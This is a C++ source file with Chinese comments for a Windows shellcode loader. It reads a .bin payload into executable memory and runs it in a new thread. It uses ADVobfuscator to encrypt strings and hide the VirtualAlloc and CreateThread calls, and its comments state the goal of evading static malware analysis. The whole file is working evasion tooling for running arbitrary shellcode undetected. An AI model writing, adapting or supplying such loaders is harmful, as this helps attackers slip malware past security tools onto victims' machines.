#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

// 引入 ADVobfuscator 的核心头文件
#include "string.h"
#include "call.h"

using namespace andrivet::advobfuscator;

int main() {
    // 1. 字符串混淆：使用 _obf 后缀在编译期加密字符串
    auto filename = "eeecaonima.bin"_obf;
    auto mode = "rb"_obf;

    FILE* file = NULL;
    size_t filesize = 0;
    unsigned char* huayihan = NULL;

    // 2. 函数调用混淆：隐藏 fopen_s 的直接调用
    // 生成编译期随机数作为状态机密钥，然后包装函数
    constexpr auto r_fopen = call::generate_random(11);
    const ObfuscatedCall obf_fopen{ r_fopen, &fopen_s };

    // 执行包装后的函数。注意：混淆的字符串不可直接传递，必须调用 .decode() 进行运行时解码
    errno_t err = obf_fopen(r_fopen, &file, filename.decode(), mode.decode());


    fseek(file, 0, SEEK_END);
    filesize = ftell(file);
    fseek(file, 0, SEEK_SET);


    // 3. 核心规避点：隐藏申请执行内存的 VirtualAlloc 
    // 这可以打破静态分析工具对恶意软件常见 API 的调用图分析
    constexpr auto r_valloc = call::generate_random(22);
    const ObfuscatedCall obf_valloc{ r_valloc, &VirtualAlloc };

    huayihan = (unsigned char*)obf_valloc(r_valloc, NULL, filesize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);


    fread(huayihan, 1, filesize, file);
    fclose(file);

    // 4. 核心规避点：隐藏执行 Shellcode 的 CreateThread
    constexpr auto r_cthread = call::generate_random(33);
    const ObfuscatedCall obf_cthread{ r_cthread, &CreateThread };

    HANDLE th = (HANDLE)obf_cthread(r_cthread, NULL, (SIZE_T)0, (LPTHREAD_START_ROUTINE)huayihan, NULL, (DWORD)0, NULL);

    if (th != NULL) {
        // 隐藏 WaitForSingleObject
        constexpr auto r_wait = call::generate_random(44);
        const ObfuscatedCall obf_wait{ r_wait, &WaitForSingleObject };
        obf_wait(r_wait, th, INFINITE);
    }

    return 0;
}